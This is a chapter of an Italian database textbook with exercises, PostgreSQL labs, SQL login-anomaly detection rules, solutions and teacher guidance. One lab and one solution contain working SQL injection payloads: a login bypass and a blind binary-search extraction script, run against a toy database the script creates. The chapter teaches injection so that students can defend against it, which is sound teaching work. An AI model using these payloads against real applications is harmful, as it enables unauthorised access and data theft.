<p class="esercizio"><span class="liv">◆◆</span> <b>8.</b> La tabella <code>prestiti(copia, titolo, autore, studente, classe_studente, data)</code> in quale forma normale si trova? Quali anomalie presenta? Normalizzala.</p>
<p class="esercizio"><span class="liv">◆</span> <b>9.</b> Spiega le quattro proprietà ACID con l'esempio di un bonifico.</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>10.</b> Descrivi lettura sporca, lettura non ripetibile, lettura fantasma e aggiornamento perso. Quali sono possibili con il livello Read Committed?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>11.</b> Perché un indice B+ albero richiede poche letture anche su una tabella di un miliardo di righe? Perché non si crea un indice su ogni colonna?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>12.</b> Per ciascun caso scegli il tipo di database più adatto e motiva: il carrello di un negozio online con milioni di utenti; la contabilità di un'azienda; le relazioni tra utenti, gruppi e permessi di un dominio Active Directory; le misure di temperatura di diecimila sensori ogni secondo.</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>13.</b> Una pagina permette di ordinare i risultati scegliendo la colonna, e l'applicazione costruisce <code>"… ORDER BY " + colonna</code>. Perché le query parametrizzate non bastano qui? Come si corregge?</p>
<p class="esercizio"><span class="liv">◆◆◆</span> <b>14.</b> Come può un attaccante estrarre un intero database da una pagina che risponde solo "utente esistente" o "utente inesistente"? Quante domande servono, al massimo, per un carattere ASCII stampabile?</p>

## !Laboratorio di programmazione

Per i laboratori su PostgreSQL basta un'istanza locale: su Linux il pacchetto `postgresql`, su Windows e macOS l'installatore ufficiale, oppure un container con `docker run -e POSTGRES_PASSWORD=… -p 5432:5432 postgres:16`.

### Regole di rilevamento in SQL

<p class="esercizio"><span class="lang">SQL</span><span class="liv">◆◆</span> Scrivi in SQL tre regole di rilevamento su una tabella di accessi: forza bruta seguita da un accesso riuscito, "viaggio impossibile" tra paesi diversi e riepilogo per indirizzo con la percentuale di fallimenti.</p>

Le funzioni finestra rendono queste regole molto più semplici e veloci delle versioni con le sottoquery: `COUNT(*) FILTER (…) OVER (… RANGE BETWEEN INTERVAL '60 seconds' PRECEDING AND CURRENT ROW)` conta, per ogni evento, i fallimenti dello stesso indirizzo nel minuto precedente, e `LAG` confronta ogni accesso con il precedente dello stesso utente. È lo stesso tipo di regola che il capitolo 16 ha scritto con LINQ, ma eseguita dal database, che può usare gli indici e lavorare su miliardi di righe.

```sql
-- analisi.sql - regole di rilevamento scritte in SQL (PostgreSQL)
DROP TABLE IF EXISTS accessi;
CREATE TABLE accessi (
    istante TIMESTAMPTZ NOT NULL,
    utente  TEXT NOT NULL,
    ip      INET NOT NULL,
    paese   CHAR(2) NOT NULL,
    esito   TEXT NOT NULL
);
INSERT INTO accessi VALUES
 ('2026-03-12 08:01:10+01', 'anna',  '93.40.1.20',   'IT', 'OK'),
 ('2026-03-12 09:15:00+01', 'admin', '203.0.113.7',  'NL', 'FALLITO'),
 ('2026-03-12 09:15:02+01', 'admin', '203.0.113.7',  'NL', 'FALLITO'),
 ('2026-03-12 09:15:04+01', 'root',  '203.0.113.7',  'NL', 'FALLITO'),
 ('2026-03-12 09:15:05+01', 'admin', '203.0.113.7',  'NL', 'FALLITO'),
 ('2026-03-12 09:15:07+01', 'test',  '203.0.113.7',  'NL', 'FALLITO'),
 ('2026-03-12 09:15:09+01', 'admin', '203.0.113.7',  'NL', 'OK'),
 ('2026-03-12 10:02:00+01', 'luca',  '93.40.1.31',   'IT', 'FALLITO'),
 ('2026-03-12 10:02:20+01', 'luca',  '93.40.1.31',   'IT', 'OK'),
 ('2026-03-12 12:30:00+01', 'anna',  '198.51.100.4', 'BR', 'OK'),
 ('2026-03-12 18:45:00+01', 'luca',  '93.40.1.31',   'IT', 'OK');

\echo '1) forza bruta: fallimenti dallo stesso IP nei 60 s precedenti'
SELECT istante::time, ip, utente, esito, fallimenti_60s
FROM (
    SELECT *, COUNT(*) FILTER (WHERE esito = 'FALLITO') OVER (
                  PARTITION BY ip ORDER BY istante
                  RANGE BETWEEN INTERVAL '60 seconds' PRECEDING AND CURRENT ROW
              ) AS fallimenti_60s
    FROM accessi
) t
WHERE esito = 'OK' AND fallimenti_60s >= 4;

\echo '2) viaggio impossibile: paese diverso dal precedente accesso riuscito'
SELECT utente, prec_paese || ' -> ' || paese AS spostamento,
       prec_istante::time AS da, istante::time AS a,
       istante - prec_istante AS intervallo
FROM (
    SELECT *, LAG(paese)   OVER w AS prec_paese,
              LAG(istante) OVER w AS prec_istante
    FROM accessi WHERE esito = 'OK'
    WINDOW w AS (PARTITION BY utente ORDER BY istante)
) t
WHERE paese <> prec_paese AND istante - prec_istante < INTERVAL '6 hours';

\echo '3) riepilogo per IP con percentuale di fallimenti'
SELECT ip, COUNT(*) AS eventi,
       ROUND(100.0 * COUNT(*) FILTER (WHERE esito = 'FALLITO') / COUNT(*))
           AS "% falliti",
       STRING_AGG(DISTINCT utente, ',' ORDER BY utente) AS utenti
FROM accessi GROUP BY ip ORDER BY "% falliti" DESC, eventi DESC;
```

```text
$ psql -d laboratorio -f analisi.sql
1) forza bruta: fallimenti dallo stesso IP nei 60 s precedenti
 istante  |     ip      | utente | esito | fallimenti_60s
 09:15:09 | 203.0.113.7 | admin  | OK    |              5
2) viaggio impossibile: paese diverso dal precedente accesso riuscito
 utente | spostamento |    da    |    a     | intervallo
 anna   | IT -> BR    | 08:01:10 | 12:30:00 | 04:28:50
3) riepilogo per IP con percentuale di fallimenti
      ip      | eventi | % falliti |     utenti
 203.0.113.7  |      6 |        83 | admin,root,test
 93.40.1.31   |      3 |        33 | luca
 93.40.1.20   |      1 |         0 | anna
 198.51.100.4 |      1 |         0 | anna
```

Estensioni: trasformare le regole in viste e creare una tabella degli allarmi alimentata periodicamente; aggiungere la regola "primo accesso da un paese mai visto per l'utente"; caricare un registro reale di un server SSH (`/var/log/auth.log`) con uno script Python e applicarvi le regole.

### L'aggiornamento perso e come evitarlo

<p class="esercizio"><span class="lang">Python</span><span class="lang">SQL</span><span class="liv">◆◆◆</span> Riproduci con due transazioni concorrenti su PostgreSQL l'anomalia dell'aggiornamento perso, e confronta tre correzioni: aggiornamento atomico, blocco della riga e livello <code>SERIALIZABLE</code> con ripetizione.</p>

Due thread prelevano 300 e 200 euro da un conto di 1000. Una barriera fa sì che entrambi leggano il saldo prima che l'altro scriva, il caso sfavorevole che in produzione si verifica raramente, sotto carico, ed è quindi difficilissimo da riprodurre e da trovare.

```python
"""Aggiornamento perso con PostgreSQL, e tre modi per evitarlo."""
import threading

import psycopg

DSN = "host=/tmp/pg port=5433 user=postgres dbname=banca"


def prepara() -> None:
    with psycopg.connect(DSN, autocommit=True) as c:
        c.execute("DROP TABLE IF EXISTS conti")
        c.execute("CREATE TABLE conti (id INT PRIMARY KEY, saldo INT NOT NULL "
                  "CHECK (saldo >= 0))")
        c.execute("INSERT INTO conti VALUES (1, 1000)")


def preleva_ingenuo(importo: int, barriera: threading.Barrier) -> None:
    with psycopg.connect(DSN) as c:                     # una transazione
        saldo = c.execute("SELECT saldo FROM conti WHERE id = 1").fetchone()[0]
        barriera.wait()                                 # entrambi hanno letto 1000
        c.execute("UPDATE conti SET saldo = %s WHERE id = 1", (saldo - importo,))


def preleva_atomico(importo: int, barriera: threading.Barrier) -> None:
    with psycopg.connect(DSN) as c:
        barriera.wait()
        r = c.execute("UPDATE conti SET saldo = saldo - %s WHERE id = 1 "
                      "AND saldo >= %s", (importo, importo))
        if r.rowcount == 0:
            print("   saldo insufficiente")


def preleva_bloccando(importo: int, barriera: threading.Barrier) -> None:
    with psycopg.connect(DSN) as c:
        barriera.wait()
        saldo = c.execute("SELECT saldo FROM conti WHERE id = 1 FOR UPDATE"
                          ).fetchone()[0]               # il secondo attende qui
        c.execute("UPDATE conti SET saldo = %s WHERE id = 1", (saldo - importo,))


def preleva_serializzabile(importo: int, barriera: threading.Barrier) -> None:
    for tentativo in range(1, 6):
        try:
            with psycopg.connect(DSN) as c:
                c.execute("SET TRANSACTION ISOLATION LEVEL SERIALIZABLE")
                riga = c.execute("SELECT saldo FROM conti WHERE id = 1")
                saldo = riga.fetchone()[0]
                if tentativo == 1:
                    barriera.wait()
                c.execute("UPDATE conti SET saldo = %s WHERE id = 1",
                          (saldo - importo,))
            return                                      # COMMIT riuscito
        except psycopg.errors.SerializationFailure:
            print("   conflitto rilevato: la transazione viene ripetuta")


def prova(nome: str, funzione) -> None:
    prepara()
    barriera = threading.Barrier(2)
    t = [threading.Thread(target=funzione, args=(importo, barriera))
         for importo in (300, 200)]
    for x in t:
        x.start()
    for x in t:
        x.join()
    with psycopg.connect(DSN) as c:
        saldo = c.execute("SELECT saldo FROM conti WHERE id = 1").fetchone()[0]
    esito = "corretto" if saldo == 500 else "SBAGLIATO"
    print(f"{nome:<29} saldo finale {saldo}  ({esito}, atteso 500)")


if __name__ == "__main__":
    prova("lettura poi scrittura", preleva_ingenuo)
    prova("aggiornamento atomico", preleva_atomico)
    prova("SELECT … FOR UPDATE", preleva_bloccando)
    prova("SERIALIZABLE con ripetizione", preleva_serializzabile)
```

```text
$ python3 aggiornamento_perso.py
lettura poi scrittura         saldo finale 700  (SBAGLIATO, atteso 500)
aggiornamento atomico         saldo finale 500  (corretto, atteso 500)
SELECT … FOR UPDATE           saldo finale 500  (corretto, atteso 500)
   conflitto rilevato: la transazione viene ripetuta
SERIALIZABLE con ripetizione  saldo finale 500  (corretto, atteso 500)
```

Nella versione ingenua entrambe le transazioni leggono 1000, e l'ultima che scrive cancella il prelievo dell'altra: la banca ha perso 300 euro (o 200, secondo l'ordine). L'aggiornamento atomico lascia al database il calcolo, e controlla nella stessa istruzione che il saldo basti. `FOR UPDATE` blocca la riga: il secondo prelievo attende il `COMMIT` del primo e legge il saldo aggiornato. Con `SERIALIZABLE`, PostgreSQL rileva che il risultato non corrisponde a nessuna esecuzione in sequenza e annulla una transazione con un errore di serializzazione: l'applicazione deve essere pronta a ripeterla, ed è proprio ciò che fa il ciclo dei tentativi. Estensioni: provare con `REPEATABLE READ` e spiegare l'errore ottenuto; causare deliberatamente uno stallo con due trasferimenti incrociati e leggere il messaggio di PostgreSQL; ripetere l'esperimento senza barriera, con mille prelievi da dieci thread.

### Indici e piani di esecuzione

<p class="esercizio"><span class="lang">SQL</span><span class="liv">◆◆</span> Genera un milione di eventi in una tabella e confronta, con <code>EXPLAIN ANALYZE</code>, la stessa ricerca senza indice e con indice; verifica quando l'indice non può essere usato.</p>

La funzione `generate_series` di PostgreSQL produce le righe direttamente nel database, molto più velocemente di un milione di `INSERT` da un programma.

```sql
-- indici.sql - un milione di eventi, con e senza indice (PostgreSQL)
DROP TABLE IF EXISTS eventi;
CREATE TABLE eventi (
    id      BIGSERIAL PRIMARY KEY,
    istante TIMESTAMPTZ NOT NULL,
    ip      INET NOT NULL,
    utente  TEXT NOT NULL,
    esito   TEXT NOT NULL CHECK (esito IN ('OK', 'FALLITO'))
);

INSERT INTO eventi (istante, ip, utente, esito)
SELECT TIMESTAMPTZ '2026-01-01' + n * INTERVAL '30 seconds',
       ('10.' || (n % 250) || '.' || (n / 250 % 250) || '.' || (n % 7 + 1))::INET,
       'utente' || (n % 5000),
       CASE WHEN n % 20 = 0 THEN 'FALLITO' ELSE 'OK' END
FROM generate_series(1, 1000000) AS n;
ANALYZE eventi;

\echo '--- senza indice'
EXPLAIN (ANALYZE, COSTS OFF, TIMING OFF, SUMMARY ON)
SELECT istante, ip, esito FROM eventi WHERE utente = 'utente4242';

CREATE INDEX eventi_utente_idx ON eventi (utente);

\echo '--- con indice su utente'
EXPLAIN (ANALYZE, COSTS OFF, TIMING OFF, SUMMARY ON)
SELECT istante, ip, esito FROM eventi WHERE utente = 'utente4242';

\echo '--- funzione applicata alla colonna: l indice non serve'
EXPLAIN (COSTS OFF)
SELECT istante FROM eventi WHERE upper(utente) = 'UTENTE4242';

\echo '--- dimensioni'
SELECT pg_size_pretty(pg_relation_size('eventi')) AS tabella,
       pg_size_pretty(pg_relation_size('eventi_utente_idx')) AS indice;
```

```text
--- senza indice
 Gather (actual rows=200 loops=1)
   Workers Planned: 2
   ->  Parallel Seq Scan on eventi (actual rows=67 loops=3)
         Filter: (utente = 'utente4242'::text)
         Rows Removed by Filter: 333267
 Execution Time: 41.017 ms
--- con indice su utente
 Bitmap Heap Scan on eventi (actual rows=200 loops=1)
   ->  Bitmap Index Scan on eventi_utente_idx (actual rows=200 loops=1)
         Index Cond: (utente = 'utente4242'::text)
 Execution Time: 0.278 ms
--- funzione applicata alla colonna: l indice non serve
 Gather
   ->  Parallel Seq Scan on eventi
         Filter: (upper(utente) = 'UTENTE4242'::text)
--- dimensioni
 tabella | indice
 66 MB   | 6736 kB
```

Senza indice, PostgreSQL divide la lettura dell'intera tabella fra tre processi e scarta quasi un milione di righe; con l'indice ne legge solo 200, e la query è circa 150 volte più veloce. Applicando `upper()` alla colonna, l'indice non corrisponde più alla condizione e si torna alla lettura completa; la soluzione è un indice sull'espressione, `CREATE INDEX ON eventi (upper(utente))`. L'indice occupa circa un decimo della tabella. Estensioni: creare un indice composto `(utente, istante)` e misurare una ricerca degli eventi di un utente in un intervallo di date; misurare quanto rallenta l'inserimento di centomila righe con uno, tre e cinque indici; provare `ip << '10.42.0.0/16'` con un indice GiST sulla colonna `inet`.

### Anatomia di un'iniezione SQL

<p class="esercizio"><span class="lang">Python</span><span class="lang">SQL</span><span class="liv">◆◆◆</span> Su un database SQLite creato dal programma stesso, aggira un controllo di accesso con un'iniezione SQL, estrai un segreto da una funzione che risponde solo sì o no, e verifica che la versione parametrizzata resista allo stesso attacco.</p>

```python
"""Iniezione SQL: accesso aggirato ed estrazione cieca, poi la correzione.
Solo per laboratorio, su un database creato qui."""
import hashlib
import sqlite3

db = sqlite3.connect(":memory:")
db.executescript("""
    CREATE TABLE utenti (id INTEGER PRIMARY KEY, nome TEXT UNIQUE, hash TEXT);
    CREATE TABLE segreti (id INTEGER PRIMARY KEY, valore TEXT);
    INSERT INTO segreti (valore) VALUES ('FLAG{query_parametrizzate}');
""")


def h(password: str) -> str:          # solo per l'esempio: in realtà Argon2id
    return hashlib.sha256(password.encode()).hexdigest()


db.execute("INSERT INTO utenti (nome, hash) VALUES ('admin', ?)", (h("Q7#vLp!29xz"),))


def accesso_vulnerabile(nome: str, password: str) -> bool:
    q = f"SELECT id FROM utenti WHERE nome = '{nome}' AND hash = '{h(password)}'"
    return db.execute(q).fetchone() is not None


def esiste_vulnerabile(nome: str) -> bool:     # "nome utente disponibile?"
    q = f"SELECT 1 FROM utenti WHERE nome = '{nome}'"
    return db.execute(q).fetchone() is not None


def esiste_sicuro(nome: str) -> bool:
    return db.execute("SELECT 1 FROM utenti WHERE nome = ?",
                      (nome,)).fetchone() is not None


print("1. accesso con password sbagliata:", accesso_vulnerabile("admin", "x"))
print("2. accesso con nome = admin' -- :  ", accesso_vulnerabile("admin' --", "x"))


# 3. estrazione cieca: il servizio risponde solo sì o no, ma ogni risposta
#    dice se una condizione scelta dall'attaccante è vera
def oracolo(condizione: str) -> bool:
    return esiste_vulnerabile(f"admin' AND ({condizione}) --")


lunghezza = next(n for n in range(1, 100)
                 if oracolo(f"(SELECT length(valore) FROM segreti) = {n}"))
segreto, domande = "", 1 + lunghezza
for pos in range(1, lunghezza + 1):
    basso, alto = 32, 126                          # ricerca binaria sul codice
    while basso < alto:                            # ASCII del carattere
        medio = (basso + alto) // 2
        domande += 1
        if oracolo(f"unicode(substr((SELECT valore FROM segreti), {pos}, 1))"
                   f" > {medio}"):
            basso = medio + 1
        else:
            alto = medio
    segreto += chr(basso)
print(f"3. segreto estratto con {domande} domande sì/no: {segreto}")

# 4. la versione parametrizzata tratta lo stesso input come un nome qualsiasi
carico = "admin' AND (SELECT length(valore) FROM segreti) > 0 --"
print("4. versione sicura, stesso carico:", esiste_sicuro(carico))
```

```text
$ python3 iniezione.py
1. accesso con password sbagliata: False
2. accesso con nome = admin' -- :   True
3. segreto estratto con 200 domande sì/no: FLAG{query_parametrizzate}
4. versione sicura, stesso carico: False
```

Il secondo tentativo entra come amministratore senza conoscere la password: il commento `--` elimina dalla query il controllo dell'hash. Il terzo è più istruttivo, perché la funzione attaccata sembra innocua: dice solo se un nome utente esiste. Eppure ogni risposta rivela un bit, e con una ricerca binaria sul codice di ogni carattere bastano sette domande per carattere (2<sup>7</sup> = 128 > 95 caratteri stampabili): 26 caratteri richiedono 200 domande in tutto, compresa la ricerca della lunghezza, cioè una frazione di secondo. sqlmap fa lo stesso su un sito reale. La versione parametrizzata cerca semplicemente un utente che si chiama, letteralmente, `admin' AND (…) --`, e non lo trova. Estensioni: realizzare una variante *time-based* in PostgreSQL con `pg_sleep`; esaminare con sqlmap (`sqlmap -u … --batch`) una delle applicazioni vulnerabili di DVWA in un laboratorio isolato; aggiungere la registrazione delle query anomale e verificare che l'attacco cieco produca centinaia di righe sospette in pochi secondi.

## !Progetto del capitolo

!!! progetto "Progetto: la base di dati della biblioteca scolastica"
    **Obiettivo.** Progettare, realizzare e mettere in sicurezza la base di dati della biblioteca usata nei progetti dei capitoli 15 e 18, documentando ogni scelta.

    **Requisiti funzionali.**

    1. Analisi dei requisiti e diagramma E-R con libri, autori, editori, copie, utenti, classi, prestiti, prenotazioni e sanzioni per i ritardi.
    2. Schema relazionale in BCNF su PostgreSQL, con chiavi, vincoli `CHECK` (per esempio un prestito non può terminare prima di iniziare) e un vincolo che impedisca due prestiti aperti della stessa copia.
    3. Almeno dieci query documentate, tra cui: libri più prestati per classe con le funzioni finestra, ritardatari, disponibilità di un titolo, catalogo con ricerca nel testo (`tsvector`).
    4. Migrazioni versionate e uno script che generi dati di prova realistici (almeno centomila prestiti).
    5. Un'analisi delle prestazioni con `EXPLAIN ANALYZE` delle cinque query più frequenti, prima e dopo la creazione degli indici.

    **Requisiti di sicurezza.** Tre ruoli del database (applicazione, sola lettura per le statistiche, amministratore) con privilegi minimi; sicurezza a livello di riga perché uno studente veda solo i propri prestiti; connessioni con TLS; backup automatico cifrato con una prova di ripristino documentata; tabella di audit alimentata da trigger per le modifiche ai prestiti.

    **Collegamento con la sicurezza.** Una relazione che descriva come lo schema resisterebbe a un'applicazione compromessa con un'iniezione SQL: quali dati l'attaccante potrebbe leggere o modificare con le credenziali dell'applicazione, e quali no grazie ai privilegi e alla sicurezza a livello di riga.

    **Valutazione suggerita.** Progettazione e normalizzazione (30%), query e prestazioni (25%), sicurezza (30%), documentazione (15%).

## !Soluzioni degli esercizi di teoria

1. Chiave candidata: un insieme minimo di colonne che identifica ogni riga, per esempio `email` in `studenti` (se fosse obbligatoria) o `nome` in `classi`. Chiave primaria: la candidata scelta, qui `id` in ogni tabella. Chiave esterna: `voti.studente_id`, che fa riferimento a `studenti.id`.
2. I vincoli valgono per qualsiasi programma o persona che modifichi i dati, anche con strumenti manuali o applicazioni diverse; vengono verificati in modo atomico anche con accessi concorrenti, cosa difficile da garantire nel codice; e documentano le regole nello schema stesso.
3. `SELECT m.nome, COUNT(v.id) AS voti, ROUND(AVG(v.valore), 2) AS media FROM materie m LEFT JOIN voti v ON v.materia_id = m.id GROUP BY m.id, m.nome ORDER BY media DESC NULLS LAST;` (`COUNT(v.id)` conta zero per le materie senza voti, e `NULLS LAST` mette in fondo le loro medie nulle).
4. 0, 2 e 3. `email = NULL` è sempre sconosciuto, quindi nessuna riga soddisfa il `WHERE`; `IS NULL` è il controllo corretto; `COUNT(email)` conta solo i valori non nulli, cioè 3 su 5.
5. `WHERE` filtra le righe prima del raggruppamento e non può usare funzioni di aggregazione; `HAVING` filtra i gruppi dopo. Esempio: `SELECT studente_id, AVG(valore) FROM voti WHERE data >= '2026-09-01' GROUP BY studente_id HAVING AVG(valore) < 6;` (gli studenti con media insufficiente nei voti dell'anno in corso).
6. La colonna `studente_id` di `tutor` contiene almeno un `NULL`: `id NOT IN (…, NULL)` equivale a `id <> … AND id <> NULL`, e la seconda condizione è sempre sconosciuta. Corretta: `SELECT * FROM studenti s WHERE NOT EXISTS (SELECT 1 FROM tutor t WHERE t.studente_id = s.id);`.
7. `editori(id, nome)`; `libri(id, titolo, anno, editore_id → editori)`; `autori(id, cognome, nome)`; `libri_autori(libro_id → libri, autore_id → autori, PRIMARY KEY (libro_id, autore_id))`; `copie(inventario PRIMARY KEY, libro_id → libri)`; `prestiti(id, inventario → copie, studente_id → studenti, inizio, fine)`, con un vincolo (per esempio un indice unico parziale su `inventario WHERE fine IS NULL`) che impedisca due prestiti aperti della stessa copia.
8. È in 1NF ma non in 2NF né in 3NF: titolo e autore dipendono dalla copia, la classe dipende dallo studente. Anomalie: titolo e classe ripetuti in ogni prestito; cambiare classe a uno studente richiede di aggiornare tutti i suoi prestiti; non si può registrare una copia mai prestata; cancellando l'ultimo prestito si perde il titolo della copia. Normalizzata: `copie(copia, libro_id)`, `libri(id, titolo, autore)` (meglio con la tabella degli autori dell'esercizio 7), `studenti(id, classe)`, `prestiti(copia, studente, data)`.
9. Atomicità: addebito e accredito avvengono entrambi o nessuno. Consistenza: nessun conto scende sotto zero se c'è un vincolo, e la somma dei saldi non cambia. Isolamento: un'altra transazione non vede mai il denaro "in volo", già tolto da un conto e non ancora aggiunto all'altro. Durabilità: dopo la conferma il bonifico non si perde, nemmeno con un'interruzione di corrente.
10. Lettura sporca: vedere dati non confermati da un'altra transazione. Non ripetibile: rileggendo una riga la si trova modificata da un'altra transazione confermata. Fantasma: ripetendo una query compaiono righe nuove. Aggiornamento perso: due transazioni leggono lo stesso valore e la scrittura di una cancella quella dell'altra. Con Read Committed sono possibili tutte tranne la lettura sporca.
11. Ogni nodo occupa una pagina e contiene centinaia di chiavi, quindi l'albero è molto basso: con 500 chiavi per nodo, quattro livelli indirizzano più di sessanta miliardi di righe, e una ricerca richiede quattro o cinque letture, quasi sempre con i livelli alti già in memoria. Ogni indice occupa spazio e va aggiornato a ogni inserimento, modifica e cancellazione, rallentando le scritture; serve solo sulle colonne usate nelle ricerche.
12. Carrello: chiave-valore (Redis, DynamoDB), accesso per utente e scalabilità. Contabilità: relazionale, per le transazioni ACID e i vincoli. Active Directory: database a grafo, per i percorsi tra utenti, gruppi e permessi, come fa BloodHound. Sensori: database per serie temporali (InfluxDB, TimescaleDB) o a colonne (Cassandra), ottimizzati per enormi volumi di scritture ordinate nel tempo.
13. I parametri sostituiscono solo valori, non nomi di colonne o parole chiave SQL; un parametro al posto del nome della colonna verrebbe trattato come una costante. Si corregge con un elenco di colonne ammesse: `ordini = {"cognome": "cognome", "data": "nascita"}` e `colonna = ordini.get(scelta, "cognome")`, inserendo nella query solo valori presi dall'elenco.
14. Con un'iniezione cieca: si aggiunge alla condizione una domanda sul database (`AND substr((SELECT password FROM utenti LIMIT 1), 1, 1) > 'm'`) e si osserva se la risposta è "esistente" o "inesistente". Ripetendo la domanda per ogni posizione e restringendo l'intervallo si ricava ogni carattere; con la ricerca binaria su 95 caratteri stampabili servono al massimo 7 domande, perché 2<sup>7</sup> = 128 ≥ 95.

## !Per l'insegnante

!!! aula "Suggerimenti per le lezioni"
    - **Tempi**: circa 30 ore: modello relazionale e DDL (4 ore), interrogazioni SQL (8 ore), progettazione e normalizzazione (6 ore), transazioni e indici (5 ore), NoSQL (2 ore), sicurezza (5 ore), più il laboratorio.
    - **SQL si impara scrivendo**: tanti esercizi brevi su uno schema realistico e familiare (la scuola, la biblioteca, un negozio), con risultati verificabili; piattaforme come SQLBolt, pgexercises e Mode SQL Tutorial offrono esercizi graduati con correzione automatica.
    - **Disegnare prima di scrivere**: chiedere sempre il diagramma E-R prima dello schema, e discutere in classe le scelte di cardinalità con esempi reali e casi limite (uno studente che cambia classe a metà anno, un libro senza autore noto).
    - **Le anomalie si vedono meglio di quanto si spieghino**: aprire due terminali `psql` affiancati e far eseguire agli studenti le due transazioni a turno, osservando blocchi, attese e anomalie.
    - **Iniezione SQL con giudizio**: le esercitazioni sullo sfruttamento si fanno solo su applicazioni preparate (DVWA, Juice Shop, il laboratorio del capitolo), ricordando le conseguenze legali dei test non autorizzati (capitolo 38).
    - **Errori comuni**: `= NULL` invece di `IS NULL`; dimenticare la condizione di join (prodotto cartesiano); colonne non raggruppate nel `SELECT`; `UPDATE` senza `WHERE`; concatenare stringhe nelle query; un indice su ogni colonna "per sicurezza".
    - **Verifica**: esercizi 1–5, 7–9 e 12 per lo scritto; 6, 10, 11, 13 e 14 per l'orale; il progetto come valutazione del modulo, con una discussione dello schema davanti alla classe.

## !Letture consigliate

- A. Silberschatz, H. F. Korth, S. Sudarshan, *Database System Concepts*, 7ª edizione, McGraw-Hill. Il manuale universitario di riferimento.
- P. Atzeni, S. Ceri, P. Fraternali, S. Paraboschi, R. Torlone, *Basi di dati*, McGraw-Hill. Il testo italiano più usato nelle università.
- M. Winand, *SQL Performance Explained* e il sito use-the-index-luke.com, sugli indici e sulle prestazioni.
- La documentazione di PostgreSQL (postgresql.org/docs), una delle migliori documentazioni tecniche esistenti, con un ottimo tutorial iniziale.
- M. Kleppmann, *Designing Data-Intensive Applications*, O'Reilly, per i database distribuiti e il confronto tra modelli.
- OWASP, *SQL Injection Prevention Cheat Sheet* e *Query Parameterization Cheat Sheet*.

